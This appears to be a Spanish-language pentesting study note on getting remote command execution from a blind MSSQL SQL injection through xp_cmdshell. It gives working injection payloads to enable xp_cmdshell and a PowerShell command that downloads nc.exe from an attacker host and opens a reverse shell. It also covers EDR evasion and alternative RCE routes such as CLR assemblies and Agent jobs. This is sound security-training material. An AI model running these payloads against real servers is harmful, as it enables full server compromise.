---
tags:
  - Web/Red-Team
  - SQLi
  - Pentesting/Explotacion
Descripción: "RCE en MSSQL vía xp_cmdshell cuando la inyección corre como sysadmin: habilitarlo, confirmar a ciegas, y las alternativas cuando está bloqueado"
Fecha de actualización: 2026-12-10
Nota previa: "[[09 - Exfiltración Out-of-Band por DNS]]"
Nota siguiente: "[[11 - MSSQL robo de hashes NetNTLM]]"
Area: "[[SQLi Blind.base|SQLi Blind]]"
---
Si la inyección se ejecuta como el usuario `sa` (o cualquier cuenta con rol `sysadmin`), MSSQL permite ejecutar **comandos arbitrarios** del sistema operativo vía `xp_cmdshell`. Esto convierte la SQLi en un compromiso total del servidor —el equivalente MSSQL de la [[08 - Escritura de archivos|web shell]] en MySQL, pero más directo—. Es posible porque <mark style="background: #FFB8EBA6;">MSSQL soporta consultas apiladas (`;`)</mark>, así que tras la query vulnerable encadenamos las nuestras.

# Paso 1: verificar privilegios

`xp_cmdshell` exige rol `sysadmin`. Se comprueba con `IS_SRVROLEMEMBER`:

```sql
maria' AND IS_SRVROLEMEMBER('sysadmin')=1-- -
```

Si la respuesta del [[03 - Diseño del oráculo booleano|oráculo]] es verdadera (`taken`), somos `sysadmin`.

> [!info]+
> Si no eres `sysadmin`, no cierres esta vía todavía. Comprueba `IS_SRVROLEMEMBER('sysadmin','sa')` y, sobre todo, si tienes el permiso `IMPERSONATE` sobre un login privilegiado: `EXECUTE AS LOGIN='sa'` te convierte en `sa` dentro de la sesión. También la pertenencia a roles como `CONTROL SERVER` o a `sysadmin` vía un [[00 - Introducción a MSSQL|servidor vinculado]] donde sí lo seas. La escalada local de MSSQL es un tema en sí mismo.

# Paso 2: habilitar `xp_cmdshell`

Por ser un objetivo obvio de ataque, <mark style="background: #ADCCFFA6;">`xp_cmdshell` viene deshabilitado por defecto</mark>, pero un `sysadmin` lo reactiva en dos pasos (primero las opciones avanzadas, luego el procedimiento):

```sql
';EXEC sp_configure 'show advanced options',1;RECONFIGURE;--
';EXEC sp_configure 'xp_cmdshell',1;RECONFIGURE;--
```

# Paso 3: confirmar la ejecución

Antes de lanzar una shell, se valida con un `ping` hacia nuestra máquina, capturando los ICMP con `tcpdump`:

```sql
';EXEC xp_cmdshell 'ping /n 4 10.10.15.2';--
```

```shell-session
$ sudo tcpdump -i tun0 icmp
... IP target > 10.10.15.2: ICMP echo request ...
```

<mark style="background: #FFB86CA6;">Recibir los 4 pings confirma ejecución de comandos</mark> sin necesidad de salida en la respuesta web —de nuevo, trabajamos a ciegas—.

> [!important]+
> Bajo qué cuenta corre `xp_cmdshell` importa para lo que viene después: por defecto es la **cuenta de servicio** del motor (`nt service\mssqlserver`, o una cuenta de dominio gestionada). Si en lugar de eso el servicio corre como `LocalSystem`, ya eres `SYSTEM`. Y si la cuenta de servicio tiene `SeImpersonatePrivilege` (lo tiene casi siempre), una familia de exploits tipo *Potato* escala a `SYSTEM` desde ahí — es la continuación natural hacia [[Active Directory.base|Active Directory]].

# Paso 4: reverse shell

El patrón clásico ([[03 - Reverse shells|reverse shell]]; detalle en [[06 - Shells en Windows|Shells en Windows]]): descargar `nc.exe` desde nuestra máquina y conectar de vuelta:

```powershell
(new-object net.webclient).downloadfile("http://10.10.15.2/nc.exe","c:\windows\tasks\nc.exe");
c:\windows\tasks\nc.exe -nv 10.10.15.2 9999 -e c:\windows\system32\cmd.exe;
```

Para evitar problemas con las comillas anidadas, se codifica el comando en **UTF-16LE + Base64** y se pasa con `-enc`:

```shell-session
$ python3 -c 'import base64; print(base64.b64encode(("""PAYLOAD""").encode("utf-16-le")).decode())'
```

```sql
';EXEC xp_cmdshell 'powershell -exec bypass -enc KABuAGUAdwA...';--
```

Con un `python3 -m http.server 80` sirviendo `nc.exe` y un `nc -nvlp 9999` escuchando, la inyección devuelve una shell.

> [!warning]+
> <mark style="background: #FF5582A6;">Descargar un `nc.exe` a disco es la forma más detectable de hacer esto en 2026</mark>: el binario tiene firma AV conocida y `downloadfile` + ejecución desde `C:\Windows\Tasks` es un patrón que cualquier EDR marca. Alternativas más limpias: una reverse shell PowerShell *fileless* (sin tocar disco), un payload de [[Sliver.base|Sliver]]/Mythic, o `ConPtyShell` para una TTY completa. Pero cada capa de sigilo añade complejidad; para una PoC, basta con confirmar el RCE y no dejar binarios.

# Cuando `xp_cmdshell` está bloqueado

`xp_cmdshell` es lo primero que un administrador competente deshabilita y lo primero que un EDR vigila. Las vías alternativas de RCE en MSSQL, en orden aproximado de sigilo:

| Vía | Mecanismo | Requisito |
| - | - | - |
| **OLE Automation** | `sp_OACreate 'WScript.Shell'` → `Run` | `sysadmin` + opción `Ole Automation Procedures` |
| **CLR assemblies** | Cargar un ensamblado .NET con `CREATE ASSEMBLY` y exponer un método | `sysadmin`; `clr enabled` y, desde 2017, `clr strict security` complica el *unsafe* |
| **SQL Server Agent jobs** | Crear un *job* con un paso de tipo `CmdExec` o `PowerShell` | Rol `SQLAgentUserRole` o `sysadmin`, y el Agent arrancado |
| **`xp_regwrite`** | Escribir en el registro (p. ej. una tarea de autoarranque) | `sysadmin` |
| **Linked server** | `EXEC('...') AT [SQL02]` donde sí seas `sysadmin` | Un enlace configurado |

<mark style="background: #8000E1A6;">Las CLR assemblies son la vía preferida en operaciones con Blue Team activo</mark>: se ejecutan dentro del proceso `sqlservr.exe` sin generar un proceso hijo `cmd.exe`/`powershell.exe`, que es justo la firma que delata a `xp_cmdshell`.

> [!warning]+
> **OPSEC**: <mark style="background: #FF5582A6;">`sqlservr.exe` lanzando `cmd.exe`/`powershell.exe` es una de las firmas que todo EDR moderno detecta</mark> (regla ASR de Defender incluida). Reactivar `xp_cmdshell` escribe además en el *error log* de SQL Server y genera el evento de `sp_configure`. Si vas a usarlo, hazlo sabiendo que queda registrado; y vuelve a dejarlo en `0` al terminar. En bug bounty, demuestra el RCE con un comando inocuo (`whoami`, una petición OOB) y no establezcas shell salvo autorización.

> [!info]+
> [[SQLMap.base|SQLMap]] automatiza todo esto con `--os-shell` (que elige `xp_cmdshell` u OLE según disponibilidad) y `--os-pwn` (Meterpreter). Y si ya tienes credenciales en lugar de una inyección, `impacket-mssqlclient` ofrece [[00 - Introducción a MSSQL|`enable_xp_cmdshell`]] y `nxc mssql -x` directamente.

Más allá de la ejecución directa, MSSQL puede usarse para **robar credenciales de red** forzando autenticaciones salientes: [[11 - MSSQL robo de hashes NetNTLM]].

> [!info]+ Fuentes
> - [Microsoft Learn — `xp_cmdshell`](https://learn.microsoft.com/en-us/sql/relational-databases/system-stored-procedures/xp-cmdshell-transact-sql) (deshabilitado por defecto, cuenta de servicio) y [opción de configuración](https://learn.microsoft.com/en-us/sql/database-engine/configure-windows/xp-cmdshell-server-configuration-option)
> - [Microsoft Learn — CLR Integration security](https://learn.microsoft.com/en-us/sql/relational-databases/clr-integration/security/clr-integration-security) (`clr strict security` desde SQL Server 2017)
> - [MSSQL for Pentester — command execution (HackTricks)](https://book.hacktricks.xyz/network-services-pentesting/pentesting-mssql-microsoft-sql-server) (OLE Automation, CLR, Agent jobs)
